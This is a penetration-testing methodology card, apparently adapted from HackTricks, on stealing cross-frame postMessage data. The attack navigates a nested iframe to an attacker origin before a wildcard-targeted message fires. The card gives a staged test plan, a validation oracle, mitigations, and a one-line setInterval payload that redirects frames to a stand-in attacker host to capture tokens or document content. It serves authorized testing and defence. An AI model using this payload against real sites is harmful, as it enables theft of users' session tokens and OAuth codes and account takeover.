# Steal postMessage by Navigating a Child Iframe

`pentesting-web/postmessage-vulnerabilities/steal-postmessage-modifying-iframe-location.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/postmessage-vulnerabilities/steal-postmessage-modifying-iframe-location.md)

> A framed page that sends sensitive data via postMessage(..., '*') is robbed by navigating its intended receiving (nested) frame to an attacker origin before the message fires, so the wildcard targetOrigin delivers the data to the attacker.

## Fire when you see (fingerprints)
- Target page lacks X-Frame-Options and CSP frame-ancestors (framable)
- Framed page contains a nested iframe that receives data
- Sender uses postMessage(data, "*") (wildcard targetOrigin) or an incorrect targetOrigin
- Sensitive data (tokens, doc content) delivered cross-frame via web messaging
- Window reference retained to a child/parent/opener permitting cross-origin navigation


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* a candidate page is framable and holds a nested iframe that receives sensitive data. *do:* frame a candidate (a checkout / payment flow, a social-login/OAuth popup, an embedded widget), inspect the `window.frames[...]` tree, watch for a sender doing `postMessage(data,'*')`. *expect:* page frames (no XFO / `frame-ancestors`), a nested receiver frame exists, sender uses wildcard/incorrect targetOrigin. *→* pass: P1 · fail: frame-denied OR exact targetOrigin OR no nested receiver → class absent, stop.
- [P0.2] two owned origins: victim = your own session on the target (own token/doc); attacker = your host serving `exploit.html`. Proxy on; capture the normal postMessage traffic (DevTools) as baseline.

**P1 · Surface mapping**
- [P1.1] Checkout/`pay` payment-provider iframe stack — prime sensitive-data case (token/PAN/3DS posted cross-frame).
- [P1.2] A social-login/OAuth / SSO popup-or-iframe (where an OAuth integration is in scope) — auth code/token relayed via postMessage.
- [P1.3] Embedded third-party widget with a nested frame (e.g. an analytics tag, Trustpilot, chat) that relays data.

**P2 · Detection probes**
- [P2.1] *do:* hook `window.postMessage` / read the sender source and record each `targetOrigin` on messages carrying secrets. *expect:* `'*'` or non-pinned origin. *→* pass: P3 · fail: exact origin pinned → next surface.
- [P2.2] *trigger:* a wildcard sender found. *do:* from a parent you control, write `frames[i]…location` to confirm the exact nested receiver is cross-origin-navigable (write allowed, read blocked). *expect:* receiver frame navigates. *→* pass: P3 · fail: navigation blocked (sandbox/allow-nav) → stop.

**P3 · Confirmation**
- [P3.1] *do:* run the deterministic race — frame the victim, after a delay `setInterval`-renavigate the exact nested receiver to the attacker origin BEFORE the message fires (use the setInterval payload in Payloads; inspect the real frame indexes, don't copy them blindly — Notes). *expect:* the attacker document receives the wildcard message with the real secret. *→* pass: P4. Floor: victim = your own session/data.

**P4 · Exploitation ladder**
- [P4.1] *do:* capture ONE posted secret (your own token/doc content) at the attacker origin and log it. *expect:* one sensitive payload delivered to the attacker frame = demonstrated. *→* P5. Floor: a single own-account capture proves it — stop; no scaling, no third-party data.

**P5 · Escalation & chaining**
- [P5.1] *do:* map captured-secret impact and the same-primitive variants — payment token → fraudulent-charge path (DOCUMENT only; money = operator approval); OAuth code → account-link/ATO (chain to OAuth / open-redirect); and note the same race applies to child/parent/opener wherever a window ref is retained (card Escalation) — re-test opener-based OAuth popups. *expect:* a named chain + pivot condition, or a second instance. *→* ceiling = token-theft / ATO as demonstrated. Floor: no payment abuse; both accounts yours.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline postMessage (normal targetOrigin+data) + the exploit HTML + the attacker-side received message (screenshot/console) + the raw frame hierarchy + before/after navigation; video PoC (the race is clearest on video). 8-gate; severity = what was actually stolen (demonstrated ceiling); redact your own token in evidence.

**P7 · Write-back**
- Record confirmed / refuted (e.g. "all senders pin an exact origin — refuted") / blocked-by-control (`frame-ancestors`/XFO present; nav blocked) + evidence ref to this card's `## Live results` + memory. Refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a headless browser replays the exploit page — frame the (framable) victim, then `setInterval`-renavigate the EXACT nested receiver to the attacker origin BEFORE the wildcard message fires — and the operator's OWN sensitive payload (own token / own doc content) is **RECEIVED in the attacker-origin document's `message` handler** (observed in the attacker context), not merely that the frame navigated or the markup appeared. Confirm against a negative control: a sender that pins an exact `targetOrigin` delivers NOTHING to the attacker frame.
- **Success shapes:** wildcard `postMessage(data,'*')` (or a non-pinned / incorrect `targetOrigin`) sender + a cross-origin-navigable nested receiver (writing `frames[i]…location` allowed, reading blocked) → secret lands in the replacement document; the same race via a child / parent / **opener** window wherever a window reference is retained and the browser permits that navigation (re-test opener-based OAuth popups). A sender that pins the exact origin, a receiver blocked by `sandbox`/allow-nav, or framing denied by XFO/`frame-ancestors`, is a TRUE NEGATIVE (class absent) — not a missing shape.
- **Benign proof (floor):** victim = the operator's own session/data on the target; capture ONE own secret delivered to the attacker frame = proof, then STOP — no scaling, no third-party data; payment-token → fraudulent-charge stays DOCUMENT-only (money needs operator approval); redact your own token in evidence.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: cross-frame theft of a sensitive postMessage payload (session/auth token, document content) = High; a stolen token that demonstrably takes over the controlled account, or an OAuth code → account-link/ATO = Critical. Precondition = target framable (no XFO / `frame-ancestors`) + wildcard/incorrect `targetOrigin` sender + a navigable nested receiver + victim visits the attacker frame (UI:R) — recorded separately.
- **Fallback:** clean deterministic oracle (the own secret observed arriving in the attacker-origin `message` handler under a headless replay, vs the exact-origin-pinned negative control).

**Dedup:** per-input · key = {the sender's wildcard/mismatched `targetOrigin` call-site × the framed route-template × the nested-receiver frame path} — each vulnerable sender/receiver pair is its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Frame the target and inspect the document tree (window.frames[...]) for a nested receiver frame
- Confirm the sender's postMessage targetOrigin is '*' or otherwise not origin-pinned
- Confirm X-Frame-Options / frame-ancestors are absent so framing works


## Exploitation
- Frame the victim page; after a delay, repeatedly (setInterval) navigate the specific nested receiving frame's .location to an attacker-controlled URL
- Because cross-origin interfaces allow WRITING a referenced window's location (while blocking reads), the attacker replaces the receiver document before the message is posted
- Wildcard targetOrigin then delivers the sensitive postMessage to the attacker's replacement document
- Retry navigation because the nested frame may be created asynchronously


## Escalation
- Exfiltrate any sensitive payload the sender posts (e.g. Google Docs screenshot/content in the Google VRP writeup)
- Same race applies to child, parent, or opener windows wherever a window reference is retained and the navigation is permitted


## Payloads
```
setTimeout(()=>{ setInterval(()=>{ window.frames[0].frames[0].frames[2].location='https://attacker.example/exploit.html' },100) },6000)
```


## Notes
- Frame indexes and navigation permissions vary with the document tree and browser — inspect the real hierarchy, don't copy indexes blindly
- Mitigation: exact targetOrigin on send, validate event.origin/event.source on receive, CSP frame-ancestors + XFO


## Related
- pentesting-web/postmessage-vulnerabilities
- iframe navigation / SOP cross-origin script API access
